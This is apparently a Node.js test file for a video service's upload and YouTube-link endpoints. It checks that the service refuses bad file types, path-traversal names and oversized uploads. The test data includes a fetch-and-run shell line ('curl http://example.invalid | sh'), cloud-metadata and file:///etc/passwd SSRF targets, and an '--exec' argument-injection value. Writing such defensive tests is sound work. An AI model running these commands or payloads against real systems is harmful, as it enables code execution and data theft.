import assert from 'node:assert/strict';
import { before, describe, it } from 'node:test';
import { fakeVideo, newUser } from '../lib/client.mjs';
import { accepted, cfg, refused, START, startCall } from './helpers.mjs';

describe('uploads and links (U1-U3, U7)', () => {
  let user;
  before(async () => {
    user = await newUser('upload', { credits: START });
  });

  it('refuses what is not a video of an allowed size', async () => {
    const bad = {
      'a web page': { name: 'a.html', type: 'text/html', size: 100 },
      'a script': { name: 'a.sh', type: 'application/x-sh', size: 100 },
      'an SVG': { name: 'a.svg', type: 'image/svg+xml', size: 100 },
      'a program name on a video type': { name: 'evil.exe', type: 'video/mp4', size: 100 },
      'nothing': { name: 'a.mp4', type: 'video/mp4', size: 0 },
      'a negative size': { name: 'a.mp4', type: 'video/mp4', size: -5 },
      'a fraction': { name: 'a.mp4', type: 'video/mp4', size: 1.5 },
      'a size that is text': { name: 'a.mp4', type: 'video/mp4', size: '100' },
      '100 GiB': { name: 'a.mp4', type: 'video/mp4', size: 100 * 1024 ** 3 },
      'no type': { name: 'a.mp4', size: 100 },
    };
    for (const [what, body] of Object.entries(bad)) refused(await user.post('/api/uploads', body), `uploading ${what}`, [400, 413, 415, 422]);
  });

  it('never puts the file name\'s path into the key', async () => {
    for (const name of ['../../../u/other/x.mp4', '..\\..\\x.mp4', 'a/b/c.mp4', 'x\u0000y.mp4', `${'n'.repeat(500)}.mp4`]) {
      const response = await user.startUpload({ name, size: 100 });
      if (!response.ok) {
        refused(response, `the name ${JSON.stringify(name.slice(0, 40))}`, [400, 413, 415, 422]);
        continue;
      }
      const { key } = response.body;
      assert.ok(key.startsWith(`u/${user.id}/uploads/`), `key outside the owner: ${key}`);
      assert.ok(!key.includes('..') && !key.includes('\\') && !key.includes('\u0000') && key.split('/').length === 5 && key.length < 400, `unclean key: ${key}`);
    }
  });

  async function sendAs(bytes, declared = bytes.length) {
    const started = await user.startUpload({ size: declared });
    accepted(started, 'starting');
    const { parts, failed } = await user.uploadParts(started.body, bytes);
    const response = failed ?? (await user.post(`/api/uploads/${started.body.uploadId}/complete`, { parts }));
    return { response, key: started.body.key };
  }

  it('refuses a script that calls itself a video (U3)', async () => {
    const { response, key } = await sendAs(Buffer.from('#!/bin/sh\ncurl http://example.invalid | sh\n'.padEnd(4096, ' ')));
    refused(response, 'completing a script');
    refused(await user.post('/api/jobs', user.jobRequest({ type: 'upload', key })), 'a job from a refused file');
  });

  it('refuses a playlist that calls itself a video', async () => {
    const { response } = await sendAs(Buffer.from('#EXTM3U\n#EXTINF:1,\nhttp://169.254.169.254/latest\n'));
    refused(response, 'completing a playlist');
  });

  it('refuses more bytes than were declared (U2)', async () => {
    const { response, key } = await sendAs(fakeVideo(64 * 1024), 1024);
    refused(response, 'a bigger file than declared');
    refused(await user.post('/api/jobs', user.jobRequest({ type: 'upload', key })), 'a job from it');
  });

  it('makes no job from an unfinished or deleted upload (I5)', async () => {
    const started = await user.startUpload({ size: 4096 });
    refused(await user.post('/api/jobs', user.jobRequest({ type: 'upload', key: started.body.key })), 'a job from an unfinished upload');
    const done = await user.upload();
    accepted(await user.del(`/api/uploads/${done.uploadId}`), 'deleting');
    refused(await user.post('/api/jobs', user.jobRequest({ type: 'upload', key: done.key })), 'a job from a deleted upload');
  });

  it('takes YouTube links only (U7)', async () => {
    const bad = [
      'http://169.254.169.254/latest/meta-data/',
      'https://127.0.0.1:8787/api/me',
      'file:///etc/passwd',
      'https://example.com/watch?v=dQw4w9WgXcQ',
      'https://youtube.com.evil.test/watch?v=dQw4w9WgXcQ',
      'https://evil.test@youtube.com/watch?v=dQw4w9WgXcQ',
      'https://youtube.com@evil.test/watch?v=dQw4w9WgXcQ',
      'https://www.youtube.com:8443/watch?v=dQw4w9WgXcQ',
      'https://www.youtube.com/redirect?q=http://127.0.0.1/',
      'https://youtu.be/../../etc',
      '--exec=touch pwned',
    ];
    for (const url of bad) {
      refused(await user.post('/api/jobs', user.jobRequest({ type: 'youtube', url })), `the link ${url}`, [400, 403, 422]);
    }
    refused(await user.post('/api/jobs', user.jobRequest({ type: 'file', key: '/etc/passwd' })), 'a source of an unknown type', [400, 403, 422]);
  });

  it('hands the engine a rebuilt link, never the person\'s text', async (t) => {
    const response = await user.post('/api/jobs', user.jobRequest({ type: 'youtube', url: 'https://youtu.be/dQw4w9WgXcQ?si=--exec&list=x' }));
    accepted(response, 'a youtu.be link');
    if (!cfg.fakeModal) return t.skip('no fake Modal: the start call cannot be seen');
    const call = await startCall(response.body.jobId);
    assert.ok(call, 'the fake Modal got no start call');
    assert.equal(call.payload.source.url, 'https://www.youtube.com/watch?v=dQw4w9WgXcQ');
    await user.del(`/api/jobs/${response.body.jobId}`);
  });
});
